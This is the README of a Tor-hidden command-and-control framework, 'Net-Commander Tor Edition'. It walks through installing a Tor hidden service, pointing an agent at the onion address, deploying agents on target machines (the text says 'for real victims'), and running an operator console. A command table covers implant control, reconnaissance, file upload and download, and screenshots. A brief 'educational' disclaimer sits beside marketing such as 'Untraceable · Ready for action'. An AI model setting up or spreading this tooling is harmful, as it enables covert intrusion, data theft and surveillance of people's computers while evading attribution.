# Net-Commander – Tor Edition (Onion v1.0.0)

**Net-Commander Tor Edition** is a fully anonymous, production-grade C2 framework that runs exclusively over a Tor Hidden Service v3. No public IP, no port forwarding, no clearnet exposure — your entire command & control infrastructure is permanently hidden inside the Tor network.

> **Legal Disclaimer** – For **educational purposes**, **authorized penetration testing**, and **legitimate red team operations only**. The author is not responsible for any misuse.

## Key Advantages

*   Permanent v3 .onion address (never changes, transferable to any machine)
*   Works behind any NAT, firewall, or carrier-grade NAT
*   Fully functional even when regular internet is completely disabled
*   All agent traffic forced through Tor (zero DNS or IP leaks)
*   Public IP always shows real Tor exit nodes
*   Live fleet monitoring, broadcast commands, file transfer, screenshots — everything over Tor
*   Dual-shell (CMD / PowerShell), directory navigation, persistent sessions

## Fully Automated Tor Service Installer (Windows)

The project includes a **one-click Windows installer** (`tor/main.py`) that automatically:

1.  Installs Tor as a native Windows service (auto-start on boot)
2.  Configures dual SOCKS5 ports (9050 for victims, 9051 for local testing)
3.  Generates and protects your permanent v3 Hidden Service
4.  Starts the service immediately and displays your fixed .onion address
5.  Allows you to move the entire C2 to any new machine forever (just copy the `hidden_service` folder)

No manual Tor configuration required — everything is handled automatically.

## Quick Start (Windows)

1.  **Install dependencies**
    ```bash
    pip install -r requirements.txt
    ```
2.  **Run the Tor Hidden Service installer** (requires Administrator rights)
    ```bash
    python tor\main.py
    ```
    *   Choose option 1.
    *   The installer will set up Tor as a service and show your permanent .onion address.
3.  **Copy your .onion address into the agent**
    *   Open `agent/win_client.py`
    *   Set the displayed address:
        ```python
        SERVER_ONION = "your-generated-address.onion"
        ```
4.  **Start the C2 server**
    ```bash
    python -m server
    ```
5.  **Deploy the agent on target machines**
    *   For real victims: leave `PROXY_PORT = 9050` (default).
    *   Run:
        ```bash
        python -m agent
        ```
6.  **Control your fleet**
    ```bash
    python -m cli
    ```

## Commander Quick Reference

| Command     | Description                                                 |
| :---------- | :---------------------------------------------------------- |
| `list`      | Show all online implants                                    |
| `use <id>`  | Interact with a specific target (`all` = broadcast)         |
| `info`      | Full system reconnaissance (Tor-routed public IP)           |
| `shell ps`  | Switch to PowerShell                                        |
| `overview`  | Live dashboard of entire fleet                              |
| `upload <file>` | Send file to target                                       |
| `download <path>` | Retrieve file from target                               |
| `screenshot` | Capture and download remote screenshot                      |
| `cd <path>` | Change remote working directory                             |
| `exit`      | Quit                                                        |

Version: 1.0.0 – Ultimate Onion Edition
Status: Permanently hidden · Untraceable · Ready for action